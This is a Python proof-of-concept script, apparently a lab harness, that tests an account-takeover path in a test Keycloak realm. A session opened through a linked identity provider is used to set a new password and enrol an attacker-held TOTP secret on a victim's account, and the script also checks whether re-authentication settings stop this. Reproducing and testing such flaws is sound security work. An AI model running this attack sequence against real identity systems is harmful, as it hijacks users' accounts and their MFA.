import pyotp, requests
from kc import *
from kc import Admin, Browser
KC = Admin("http://kc:8080")
attacker = lambda e, **k: {"username": e, "password": "attacker-chosen", "button:linkAccount": 1, **k}
bob = KC.call("GET", "/duebird/users?exact=true&email=bob@a-corp.test")[0]["id"]
direct = lambda p: show(Browser().login(answers={"username": "bob@a-corp.test", "password": p}))
def setpw(p): KC.call("PUT", f"/duebird/users/{bob}/reset-password", dict(type="password", value=p, temporary=False))
def otps(): return [c for c in KC.call("GET", f"/duebird/users/{bob}/credentials") if c["type"] == "otp"]
for c in otps(): KC.call("DELETE", f"/duebird/users/{bob}/credentials/{c['id']}")
new = lambda d, h: "attacker-new-pw"
def totp_secret(d, html):
    sec = d["totpSecret"]; return pyotp.TOTP(base64.b32encode(sec.encode()).decode()).now()
def steal(act):
    b = Browser(); b.login(hint="a-safe", answers=attacker("bob@a-corp.test"))
    c = b.login(kc_action=act, answers={"password-new": new, "password-confirm": new, "totp": totp_secret}); return show(c), c.get("_action"), b.log

print("C4 CONTROL Keycloak's defaults. The attacker holds a session for bob, opened through provider A only.")
KC.call("PUT", "/duebird", dict(browserFlow="browser"))
print("   set a new password:", steal("UPDATE_PASSWORD")); print("   then signs in directly as bob, no provider:", direct("attacker-new-pw"))
setpw("bob-own-pw")
print("   set up MFA:", steal("CONFIGURE_TOTP"), "| authenticator apps on bob's account:", len(otps()))
for c in otps(): KC.call("DELETE", f"/duebird/users/{bob}/credentials/{c['id']}")
setpw("bob-own-pw")
print("   required actions available:", [(a["alias"], a["enabled"], a.get("config")) for a in KC.call("GET", "/duebird/authentication/required-actions") if a["alias"] in ("UPDATE_PASSWORD", "CONFIGURE_TOTP", "delete_credential", "UPDATE_EMAIL")])
print("4  with max_auth_age=0 on both actions:")
for act in ("UPDATE_PASSWORD", "CONFIGURE_TOTP"):
    try: KC.call("PUT", f"/duebird/authentication/required-actions/{act}/config", dict(config={"max_auth_age": "0"}))
    except Exception as e: print("   config:", act, str(e)[:200])
for act in ("UPDATE_PASSWORD", "CONFIGURE_TOTP"):
    print("  ", act, steal(act)); 
print("   direct sign-in with attacker's password:", direct("attacker-new-pw"), "| apps:", len(otps()))
# does re-authentication accept the attacker's provider instead of bob's password?
for act in ("UPDATE_PASSWORD", "CONFIGURE_TOTP"):
    b = Browser(); b.login(hint="a-safe", answers=attacker("bob@a-corp.test"))
    c = b.login(hint="a-safe", kc_action=act, answers={"username": "bob@a-corp.test", "password": lambda d, h: "attacker-chosen", "password-new": new, "password-confirm": new, "totp": totp_secret})
    print("   re-authenticating through provider A,", act, show(c), c.get("_action"), b.log)
print("   direct sign-in with attacker's password:", direct("attacker-new-pw"), "| apps:", len(otps()))
